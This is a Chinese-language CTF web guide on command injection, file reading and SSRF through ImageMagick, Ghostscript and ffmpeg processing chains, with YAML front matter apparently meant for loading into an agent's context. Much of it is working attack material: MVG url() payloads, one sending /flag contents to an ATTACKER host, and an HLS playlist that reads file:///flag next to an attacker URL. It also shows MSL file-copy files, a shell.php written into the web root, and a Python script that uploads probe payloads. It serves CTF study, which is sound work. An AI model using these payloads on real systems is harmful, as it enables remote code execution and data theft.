---
title: "CTF Web - 图像/视频处理链命令注入"
categories: ["web"]
topics:
  - "ImageMagick 委托机制与 MVG/MSL/SVG 注入"
  - "policy.xml 的 domain/rights 与常见漏配"
  - "Ghostscript 委托与 %pipe% 设备"
  - "ffmpeg concat/HLS 协议的 SSRF 与本地读"
  - "filter 层文件读取（drawtext/subtitles）"
signals:
  - "上传图片后报错含 `no decode delegate for this image format` 或 `Magick:`"
  - "缩略图 EXIF 的 Software 字段为 `ImageMagick 6.9.x` 或 `ImageMagick 7.1.x`"
  - "接口返回 `ffprobe version N-xxxxx` 或 `Invalid data found when processing input`"
  - "上传目录接受 `.mvg`、`.msl`、`.svg`、`.eps`、`.pdf` 且服务端会渲染"
  - "响应时间随图片尺寸/`-delay` 参数线性增长，说明在本地跑 convert"
  - "错误页出现 `delegates.xml`、`policy.xml`、`gs`、`rsvg-convert` 路径"
  - "请求参数里出现 `-resize`、`-thumbnail`、`-vf`、`-ss` 等命令行片段"
  - "输出文件名可由用户控制且目录可写（`out=../../var/www/x.png`）"
load_when: "目标是图片/视频上传与转码服务、报错出现 ImageMagick 或 ffmpeg 特征、需要判断是委托注入还是应用层拼接时加载本文"
---

# CTF Web - 图像/视频处理链命令注入

> **适用版本**：ImageMagick 6.9.0–6.9.13 / 7.0.1–7.1.x、Ghostscript 9.20–10.x、FFmpeg 2.8–7.x
> **最后更新**：2026-12-13
> **覆盖**：delegates 注入、MVG/MSL/SVG 图即代码、policy.xml 绕过、gs `%pipe%`、concat/HLS SSRF、filter 读文件
> **参考**：ImageMagick Security Policy、ImageMagick Command-Line Options、FFmpeg Protocols/Formats 文档、Ghostscript Use 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这类题的核心不是「上传一个 webshell」，而是「让一个解析器替我们执行」。判读顺序：先确认是哪个二进制在跑，再确认它是被 shell 调用还是被库调用，最后才谈 payload。

- 报错含 `no decode delegate for this image format` 或 `unable to load module`，说明后端是 ImageMagick 的 coder 体系，按扩展名/魔数分派解码器。
- 报错含 `Magick: unable to open image` 或 `convert: unable to open`，说明走了命令行 `convert`/`magick`，argv 拼接处极可能可注入。
- 报错含 `gs: ... Unrecoverable error`、`GPL Ghostscript`，说明 PDF/EPS/PS 被委托给 Ghostscript，攻击面从 IM 转到 PostScript。
- 报错含 `ffprobe version` / `Invalid data found when processing input` / `moov atom not found`，说明后端是 ffmpeg 家族，关注协议与 filter。
- 上传 PNG 后返回的缩略图 `identify -verbose` 里 `Software: ImageMagick 6.9.11-60`，版本号直接写在输出里。
- 页面允许上传 `.svg` 且服务端把 SVG 转 PNG，说明存在 SVG 渲染器（librsvg 或 IM 内置 MSVG），`xlink:href` 可指向 `file://`。
- 上传点只做扩展名检查而不校验内容，说明可以塞 `.mvg`/`.msl` 内容配 `.jpg` 后缀，靠 `-define` 强制 coder。
- 转码接口接受 `-ss`、`-t`、`-vf` 之类字符串参数，说明用户输入直接进了命令行，优先测命令拼接而不是解析器漏洞。
- 处理耗时与上传体积明显不成比例（1KB 文件跑 30 秒），说明命中了 `-delay`/`label:@/dev/zero` 类资源放大原语。
- 输出目录可通过 `out=` 参数穿越到 Web 根，说明最终目标是写文件而不是回显，payload 要能落盘。

决策树（看到 X → 立刻做什么）：

1. 看到 `delegate` 字样 → 先 `convert -list delegate`（若已 RCE）或从报错反推委托程序，优先打 `https:`/`url(` 的 shell 转义。
2. 看到 Ghostscript → 先测 `%pipe%` 是否被 `-dSAFER` 拦住，拦住则转 CVE-2018-16509/2019-6116 类 SAFER 绕过，而不是继续在 IM 语法上耗。
3. 看到 ffmpeg 且能控制输入 URL/文件名 → 先测 `concat:` 与 HLS playlist，这两条能同时做 SSRF 与本地读。
4. 看到 ffmpeg 且能控制 filter 字符串 → 直接 `drawtext=textfile=/flag` 或 `subtitles=filename=/flag`，不需要协议层。
5. 看到是库调用（PHP `imagick`、Python `wand`）而非命令行 → 命令拼接路线作废，只能打解析器漏洞与政策漏配。
6. 看到 policy.xml 存在 → 不要放弃，先确认它被哪个版本目录加载（`ImageMagick-6` vs `ImageMagick-7`），再找未禁的 coder。

按序补测（命中即止）：

1. 上传一张正常 PNG，取返回图/报错，确认是 IM 还是 ffmpeg。
2. 上传扩展名与内容不符的文件（PNG 头 + MVG 正文），看是否按扩展名分派。
3. 上传 `.svg` 带 `<image xlink:href="file:///etc/passwd"/>`，看渲染结果或报错是否泄露内容。
4. 上传 `.pdf` 内含 `%pipe%id` 的 PostScript 头，看 gs 是否执行。
5. 传 `-vf`/`-ss` 参数带 `;id;`，确认命令行拼接层是否存在。

## 核心知识点

### ImageMagick 的委托架构与注入点

- 解码入口按魔数 + 扩展名双判定，`-define jpeg:size=` 之类可覆盖；coder 名（`MVG`、`MSL`、`SVG`、`PS`）才是真正分派键。
- 委托分两类：内置 coder（MVG/MSL/TXT 由 IM 自己解释）与外部 delegate（PDF/EPS 交给 `gs`、SVG 交给 `rsvg-convert`）。
- `delegates.xml` 用 `%i`（输入）、`%o`（输出）、`%u`（URL）、`%l`（label）占位，再用 `<escape>` 属性声明转义字符集；转义不全即命令注入。
- CVE-2016-3714（ImageTragick）正是 `https:` 委托里 `%u` 未转义双引号，`url(https://x"|id")` 直接落到 shell。
- `%l` 用于 `label:`/`caption:` 的文本，早期版本同样不转义反引号与 `$()`。
- 即便 IM 修好，第三方 delegate（`ffmpeg`、`rsvg-convert`、`gs`）仍可能把参数拼进 shell，取决于 `delegates.xml` 里写的是 `command="gs"` 还是带管道。
- `convert` 与 `magick` 在 IM7 合并，`magick convert` 会走 legacy 兼容层，行为与 IM6 的 `convert` 有差异。
- `-list delegate` 打印全部委托，CTF 中如果能执行命令，这是第一手信息。
- 文件名以 `@` 开头会被当作「从文件读参数」（`@args.txt`），是参数注入而非命令注入。
- `-write`、`-profile`、`-comment` 都能写文件，配合路径穿越可直接落 webshell。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 有 `-list delegate` 输出 | 能执行命令 | 抄 `%u` 相关条目，造 URL 注入 |
| 只回显缩略图 | 无命令回显 | 用 DNS/HTTP 外带或盲注 `sleep` |
| 报错提示 coder 名 | 输入可指定 coder | 试 `mvg:`、`msl:`、`txt:` 前缀 |
| 只允许 jpg/png | 扩展名白名单 | 用魔数 + `-define` 或 polyglot 混内容 |
| policy 禁了 MSL | 政策生效 | 转 SVG 的 `xlink:href` 或 PS 委托 |

```bash
# 上传后本地复现同一版本行为
convert -list delegate | grep -E 'https|url|gs|ffmpeg'
identify -verbose upload.png | grep -iE 'software|delegate|format'
```

### 三类「图即代码」：MVG、MSL、SVG

- MVG 是 IM 自有的矢量绘图语言，`push graphic-context` / `fill 'url(...)'` / `image over` 都是合法指令，`url()` 会触发网络或委托。
- MVG 的 `label:@/etc/passwd` 把文件内容当文本渲染，是「读文件到像素」的经典原语，需要 `@` 读权限（policy 可禁）。
- MSL 是 XML 形式的「脚本」，`<image>`、`<read>`、`<write>`、`<exec>` 组合可直接指定输入输出路径；`<exec>` 项在部分版本可执行程序。
- `<read filename="...">` + `<write filename="...">` 构成任意文件复制，即使没有命令执行也能落地。
- SVG 由 librsvg 或 IM 内置 MSVG 渲染，`<image xlink:href="file:///etc/passwd">` 在旧 librsvg 上会读本地文件。
- SVG 的 `<script>` 在 IM 渲染路径下通常不执行（无 JS 引擎），但浏览器端渲染时会执行，注意两条链不要混。
- `xlink:href` 也接受 `http://`，构成 SSRF；`data:` 与 `inline:` 是数据内联，不走网络。
- `ephemeral:` 前缀让 IM 把中间文件写到临时目录并删除，CVE-2016-3715 类「删文件」原语来自它。
- `txt:` 与 `histogram:` 能把任意文件当图像解析，报错信息里带偏移与字节，是一种 oracle 读。
- `-format '%[fx:...]'` 的 fx 表达式可读 `%[filename]` 等属性，不能直接调 shell，但能放大 CPU。

```xml
<!-- msl 最小文件复制：不依赖 shell -->
<image>
  <read filename="/flag" />
  <write filename="/var/www/html/out.txt" />
</image>
```

### policy.xml：唯一真正的防线，也是最常漏配的地方

- policy 文件位置按版本分目录：IM6 读 `/etc/ImageMagick-6/policy.xml`，IM7 读 `/etc/ImageMagick-7/policy.xml`；两个都装时只加载对应版本那份。
- 也可由 `MAGICK_CONFIGURE_PATH` 或 `MAGICK_POLICY_*` 环境变量覆盖，容器镜像常把 policy 放在 `/usr/local/etc/ImageMagick-7/`。
- `domain` 取值包括 `coder`、`delegate`、`module`、`path`、`resource`、`filter`、`policy`；只禁 `coder="MSL"` 而漏 `delegate="https"` 等于没防。
- `rights` 是该策略**授予**的权限集合，取值 `none`/`read`/`write`/`execute`，可组合；`rights="none"` 表示全部禁止，这才是加固时的标准写法。
- 因此 `rights="read"` 只是允许读、并没有关闭写；想彻底禁掉某个 coder 必须写 `none`，写成 `read` 反而放行了读。
- 禁高危 coder 的标准写法是每条一份 `<policy domain="coder" rights="none" pattern="MSL" />`，通配符 `pattern="*"` 会连 `PNG` 一起禁掉导致业务崩。
- `domain="delegate" pattern="URL"` 拦所有 URL 委托，`pattern="HTTPS"` 只拦 https；只写 `HTTP` 时 `https:` 仍放行。
- `domain="path" rights="none" pattern="/etc/*"` 可防路径穿越读，但 `pattern` 是 glob，`/etc/passwd` 与 `/etc/../etc/passwd` 的匹配要分开验证。
- `domain="resource"` 的 `width`/`height`/`area`/`memory` 用来防解压炸弹，CTF 里常借此判断 policy 是否存在。
- `policy.xml` 语法错误时 IM 静默忽略整份文件（部分版本打印 warning 后继续），所以「文件存在」≠「策略生效」。
- 验证策略是否生效的可观测方式：提交 `mvg:` 输入，若返回 `not authorized` 则生效，返回解析错误则未生效。

```bash
# 探测 policy 是否真的拦住了 MSL / MVG
convert msl:/tmp/x.msl out.png 2>&1 | head -3
convert 'mvg:/tmp/x.mvg' out.png 2>&1 | head -3
# 期望（已加固）：not authorized `MSL' @ error/constitute.c
```

### Ghostscript 委托与 %pipe%

- PDF/EPS/PS 经 `delegates.xml` 调 `gs`，默认参数含 `-dSAFER`；`-dSAFER` 的作用是禁止 PostScript 访问文件系统与 `%pipe%`。
- `%pipe%` 是 gs 的输出设备前缀：`-sOutputFile=%pipe%id` 直接把命令当输出管道，`-dNOSAFER` 下必然执行。
- CVE-2018-16509 与 CVE-2019-6116 都是 `-dSAFER` 的绕过（通过 `.forceput`、`setdevice` 等原语重获 `%pipe%`），影响 9.2x 系列；9.50 重写 SAFER 引入 `--permit-file-*` 白名单后这类原语大多失效。
- 9.50 之后 gs 重写了 SAFER 实现（引入 `--permit-file-*`），此前 payload 基本失效，需要按版本分流。
- IM 侧即使 `-dSAFER` 生效，`policy.xml` 里没禁 `PS`/`PDF`/`EPS` coder 仍会把文件送进 gs，等于把攻击面外包。
- EPS 的 `%%BoundingBox` 头不影响执行，真正入口是 `%!PS` 后的 PostScript 代码；`showpage` 前后都能插指令。
- gs 的报错会把 PostScript 栈内容打出来（`GPL Ghostscript: Unrecoverable error, exit code 1`），可当作盲读 oracle。
- 若 `gs` 不在 PATH，IM 报 `Delegate failed`，此时转 MVG/MSL 而非继续调 PostScript。
- 部分镜像用 `mutool`/`pdftoppm` 替代 gs，`%pipe%` 不适用，改用 PDF 里的 `/Launch` action（多数查看器已禁）。

### ffmpeg 的协议层：concat、HLS 与 SSRF

- ffmpeg 的输入是 URL，协议前缀决定读取方式：`file:`、`http:`、`https:`、`tcp:`、`concat:`、`subfile:`、`data:`。
- `concat:` 协议读一个文本清单，每行 `file 'path'`；`-safe 0` 才允许绝对路径与任意协议，默认 `-safe 1` 只允许相对路径。
- CVE-2016-1897 / CVE-2016-1898 利用 HLS 的 `#EXT-X-KEY:URI=` 与 `concat` 清单读取本地文件并外带，是「上传一个播放列表换任意文件读」的模板。
- HLS 的 `#EXT-X-MEDIA`、`#EXT-X-MAP:URI=` 同样会被解引用，任何一个 URI 字段都是 SSRF 入口。
- `-protocol_whitelist file,http,https,tcp,tls` 是缓解措施；未设置时 HLS demuxer 默认允许 `file`。
- `-f concat -i list.txt` 与 `-f hls -i index.m3u8` 都会在「解析阶段」就发起请求，不需要真正解码，因此响应快、易盲测。
- `subfile:` 可截取文件区间（`subfile:,start=0,end=100`），配合报错做逐字节读。
- `data:` 协议支持 base64 内联，可作为 payload 载体绕过上传体积限制。
- `-i "http://127.0.0.1:8500/v1/..."` 是最直接的 SSRF，注意 ffmpeg 默认跟随 302。
- `-headers` 可注入自定义头，常在 SSRF 打内网 API 时用来带 token。
- `-user_agent`、`-referer` 属同一类参数，若应用把它们透传给用户，等于可控请求头。

```bash
# 用一个 m3u8 触发本地文件读取（老版本 + 未设 whitelist）
cat > evil.m3u8 <<'EOF'
#EXTM3U
#EXT-X-KEY:METHOD=AES-128,URI="file:///flag"
#EXT-X-STREAM-INF:BANDWIDTH=1280000
http://attacker/seg.ts
EOF
ffmpeg -i evil.m3u8 -f null - 2>&1 | head
```

### filter 层：不碰协议也能读文件

- `drawtext=textfile=/flag` 把文件内容画到帧上，再用 `-f image2` 输出，即可「看图得 flag」。
- `subtitles=filename=/flag` 与 `ass=filename=` 会把文件当字幕解析，报错行号可做盲读。
- `movie=/flag` 与 `amovie=` 把任意文件当输入源打开，等价于 `-i`。
- `-vf "fps=1,scale=..."` 本身无 IO，但 `lut`、`geq` 可读表达式文件（`lut=y='val*256':file=/flag`）。
- `-filter_complex` 里可嵌 `movie`，因此即使外层只允许一个输入，仍能引入第二路文件。
- 这些 filter 都要求 `--enable-libfreetype`/`--enable-libass`，报错 `No such filter: 'drawtext'` 说明编译时未开，需换路线。
- filter 字符串里的 `:` 与 `,` 是分隔符，文件名含这两个字符时要转义（`\,`、`\:`），否则解析失败而不是报错泄露。
- `-ss`/`-t` 只影响时间轴，不能读文件；把它们当读原语的题通常是误判。
- `-metadata` 可写元数据，配合 `-f mp4` 能构造带任意 EXIF 的输出，属于写入而非读取。
- 若应用层做了 shell 拼接，filter 字符串里的 `;id;`、`$(id)`、反引号优先于任何解析器漏洞。

| 读取原语 | 依赖 | 可观测差异 |
| --- | --- | --- |
| `drawtext=textfile=` | libfreetype | 输出帧出现文件文本 |
| `subtitles=filename=` | libass | 报错含行号/内容片段 |
| `movie=` | 内置 | 报错含文件头 magic |
| `concat:` | 协议未禁 | 请求清单内 URI |
| `hls` key URI | 老版本 | 外带请求带文件内容 |

## 攻击链与解题流程

### Step 1 确认后端二进制与调用方式

**目的**：区分「命令行 convert/ffmpeg」与「语言库调用」，这决定后续能否用 shell 元字符。

**命令**：
```bash
curl -s -F "file=@1x1.png;filename=a.png;type=image/png" http://T/upload
curl -s "http://T/thumb?src=/etc/passwd" | head -5
```

**失败分支**：接口只返回「处理失败」时，用超长文件名、超大像素触发不同报错；仍无信息则看 `Server` 头与静态资源版本号推断镜像。

### Step 2 判断策略层是否存在

**目的**：确认 policy.xml 是否加载、`-dSAFER` 是否生效、协议白名单是否设置。

**命令**：
```bash
curl -s -F "file=@evil.mvg;filename=evil.mvg" http://T/upload
curl -s -F "file=@evil.m3u8;filename=evil.m3u8" http://T/convert
```

**失败分支**：MVG 被 `not authorized` 拒绝时，转 MSL/SVG；HLS 被 `Protocol not found` 拒绝时，转 `-vf drawtext` 或 `subtitles`。

### Step 3 选一条最短的读/执行原语

**目的**：在已有政策约束下选路线：文件读优先 `label:@` 或 `drawtext`，执行优先 `%pipe%` 或委托注入。

**命令**：
```bash
# IM 读文件到图
convert 'label:@/flag' out.png && tesseract out.png - 2>/dev/null
# ffmpeg 读文件到图
ffmpeg -f lavfi -i color=c=white:s=800x200 -vf "drawtext=textfile=/flag:fontsize=20" -frames:v 1 out.png
```

**失败分支**：`@` 被 policy 的 `domain="path"` 拦住时，改用 MSL `<read>`；drawtext 不可用时改 `subtitles` 或 `movie`。

### Step 4 把读变成回显或外带

**目的**：解决「处理成功但看不到内容」的盲区，建立稳定回传通道。

**命令**：
```bash
# 外带：让 IM 用 url() 打我们的 HTTP
convert "mvg:push graphic-context fill 'url(http://ATTACKER/$(cat /flag))' pop graphic-context" out.png
```

**失败分支**：不能命令替换时，用 SSRF 把内容编码进路径（`http://ATTACKER/<hex>`）；无外网时改盲注：构造条件读取，用成功/失败二元差异判断。

### Step 5 落盘到 Web 目录或升级执行

**目的**：把「读」升级为「可控写入」或「RCE」，拿到最终 flag。

**命令**：
```bash
convert in.png -write /var/www/html/shell.php out.png
curl -s http://T/shell.php?c=id
```

**失败分支**：目标目录不可写时，用 `-write` 写到 `/tmp` 再借文件包含；完全无写权限时回到 Step 4 的信息泄露，只取 flag。

## 常见变体与绕过

- **MVG 的 `url()` 注入**：`fill 'url(https://x"|id")'` 借委托模板的引号闭合执行；判据是请求里出现外带 DNS 或 `id` 输出被写进图。
- **MSL 文件复制**：`<read>` + `<write>` 不碰 shell；判据是输出目录出现内容等于源文件的产物。
- **SVG `xlink:href="file://"`**：librsvg 读本地文件再渲染；判据是渲染结果里出现 `/etc/passwd` 的文本像素。
- **`label:@` 读文件**：把文件当文本标签；判据是输出图 OCR 出文件内容。
- **Ghostscript `%pipe%`**：`-sOutputFile=%pipe%id` 直接执行；判据是响应时间出现 `sleep` 或外带请求。
- **SAFER 绕过**：用 `.forceput` 重定义 `SAFER` 变量后恢复 `%pipe%`；判据是同一 payload 在 9.26 成功、9.50 失败。
- **HLS key URI 外带**：`#EXT-X-KEY:URI="file:///flag"` 让 demuxer 读文件；判据是后续请求带出 file 内容。
- **concat 清单穿越**：`file '../../../../flag'` + `-safe 0`；判据是 `Invalid data` 与正常解码的差异。
- **drawtext textfile**：不依赖协议白名单；判据是输出帧文本。
- **policy 版本目录错配**：IM7 二进制加载 IM6 的 policy；判据是 `convert -list policy` 显示 `Path: [built-in]` 而无自定义条目。
- **扩展名/魔数双判定绕过**：PNG 头 + MVG 正文，配 `-define mvg:` 或直接 `mvg:` 前缀；判据是同一文件改后缀后行为变化。

## 工具与脚本模板

1. `identify -verbose x.png` —— 看 `Software`/`Delegate`/`Properties`，确认 IM 版本与 coder。
2. `convert -list delegate` —— 全部委托命令与占位符，注入点地图。
3. `convert -list policy` —— 当前生效的 policy 路径与条目，判「是否真的加载」。
4. `convert -list format` —— 支持哪些 coder（`MVG`、`MSL`、`SVG`、`PS`）。
5. `magick -version` / `convert -version` —— IM6 与 IM7 的差异入口。
6. `gs --version` + `gs -q -dNODISPLAY -c "(x) print"` —— gs 版本与能否执行 PostScript。
7. `ffmpeg -protocols` —— 编译进来的协议列表，判 `concat`/`file` 是否可用。
8. `ffmpeg -filters | grep -E "drawtext|subtitles|movie"` —— filter 可用性，决定读文件路线。
9. `ffprobe -v trace -i evil.m3u8` —— 打印解引用过程，看哪些 URI 被请求。
10. `exiftool out.png` —— 读输出元数据，确认 `-write`/`-metadata` 是否落地。
11. `tesseract out.png -` —— OCR 读回被渲染的文件内容。
12. `curl --path-as-is -F "file=@p;filename=../../x.png"` —— 路径穿越写入测试。
13. `python3 -m http.server 80` —— 起外带接收端，确认 SSRF 与 DNS 回连。

```python
# imgprobe.py：生成三类探测文件并逐个上传，按响应分类
# 依赖：requests
import requests, sys, io
T = sys.argv[1]
MVG = b"""push graphic-context
viewbox 0 0 640 480
fill 'url(http://ATTACKER/probe)'
pop graphic-context
"""
MSL = b'<image><read filename="/etc/passwd"/><write filename="/tmp/probe.txt"/></image>'
SVG = b'<svg xmlns="http://www.w3.org/2000/svg"><image href="file:///etc/passwd" width="100" height="100"/></svg>'
cases = {"a.mvg": MVG, "a.msl": MSL, "a.svg": SVG}
for name, data in cases.items():
    r = requests.post(T.rstrip("/") + "/upload",
                      files={"file": (name, io.BytesIO(data), "image/png")}, timeout=10)
    body = r.text[:160].replace("\n", " ")
    print(f"{name:8} {r.status_code} {body}")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| MVG 上传后返回解析错误而非 `not authorized` | policy 未加载（版本目录错配） | 先确认真实加载路径，再判断策略是否生效 |
| `convert label:@/flag` 无输出 | `@` 读被 `domain="path"` 禁止 | 改 MSL `<read>` 或 SVG `file://` |
| gs payload 毫无反应 | 默认 `-dSAFER` 生效且版本 ≥9.50 | 换 MVG/ffmpeg 路线，别在 PostScript 上死磕 |
| ffmpeg 报 `Protocol not found` | 编译未含该协议或被 whitelist 拦 | 用 `-filters` 走 filter 读，绕开协议层 |
| `drawtext` 报 `No such filter` | 编译未开 libfreetype | 改 `subtitles`/`movie`/`concat` |
| 上传成功但拿不到结果 | 处理在异步 worker，输出不回到响应 | 找输出目录、任务 ID 或轮询接口 |
| 把 `-ss` 当文件读原语 | 它只做时间轴跳转 | 改用 `drawtext`/`subtitles`/`movie` |
| 以为 policy 是空文件就没防护 | `pattern="*"` 全禁也会让业务失败 | 用单个 coder 验证到底禁了哪些 |

验证：只有同一个 MVG 文件在改名为 `.png` 后行为发生变化，才能证明分派依赖扩展名而非魔数。

验证：只有 `convert -list policy` 输出里出现自定义 `Path:` 且条目匹配目标 coder，才能断言策略生效，文件存在不算证据。

验证：只有在 `ffprobe -v trace` 中看到目标 URI 被实际请求，才能认定 HLS 外带成立，仅上传成功无意义。

验证：只有输出图像的 OCR 结果包含源文件特有字符串（如 `/etc/passwd` 的 `root:x:0`），才能确认是「读文件」而非报错回显。

验证：只有当 `sleep` payload 使响应时间显著大于基线且重复三次稳定，才能判定命令执行，单次慢可能是转码开销。

## 进阶方向

1. 在 IM7 上复现 `-define registry:temporary-path` 的临时目录可控性，验证能否把中间文件写到 Web 目录并绕过 `policy` 的 `path` 限制。
2. 用 `gs -dSAFER` 的 `--permit-file-read` 白名单做对照实验，确认 9.50 之后哪些 PostScript 原语仍然能触发文件读。
3. 构造只有 3 个字节的 concat 清单触发 ffmpeg 的解析路径差异，测量 `-safe 0/1` 在 4.x 与 6.x 的行为变化。
4. 研究 libass 解析漏洞面：`subtitles` 的 ASS 样式字段是否能把任意文件内容映射进错误信息，做出稳定盲读。
5. 对 `drawtext` 的 `textfile` 做逐字节 oracle：用 `-ss` 截取不同帧配合条件渲染，评估无 OCR 环境下的读取可行性。
6. 在 Docker 里对比 `debian:bookworm` 默认 IM 与官方 `imagemagick` 镜像的 policy 默认值，统计真实世界中最常见的漏配组合。
7. 验证 `-write` 与 `-write-mask` 在 IM7 的写入限制，寻找 policy 里只禁 `coder` 未禁 `path` 时的落盘路线。

## 参考来源

- ImageMagick 安全策略文档（policy.xml 的 domain/rights 语义） —— https://imagemagick.org/script/security-policy.php（访问于 2026-12-13）
- ImageMagick 命令行选项参考（`-define`、`-write`、`-list`） —— https://imagemagick.org/script/command-line-options.php（访问于 2026-12-13）
- ImageMagick 官方仓库（delegates.xml 与 coder 实现） —— https://github.com/ImageMagick/ImageMagick（访问于 2026-12-13）
- FFmpeg 协议文档（concat、file、http、subfile） —— https://ffmpeg.org/ffmpeg-protocols.html（访问于 2026-12-13）
- FFmpeg 格式与 demuxer 文档（hls、concat demuxer） —— https://ffmpeg.org/ffmpeg-formats.html（访问于 2026-12-13）
- FFmpeg 安全相关公告 —— https://ffmpeg.org/security.html（访问于 2026-12-13）
- FFmpeg 官方仓库（filter 与协议实现） —— https://github.com/FFmpeg/FFmpeg（访问于 2026-12-13）
- Ghostscript 官方文档（`-dSAFER` 与 `%pipe%` 设备） —— https://ghostscript.readthedocs.io/en/latest/Use.html（访问于 2026-12-13）
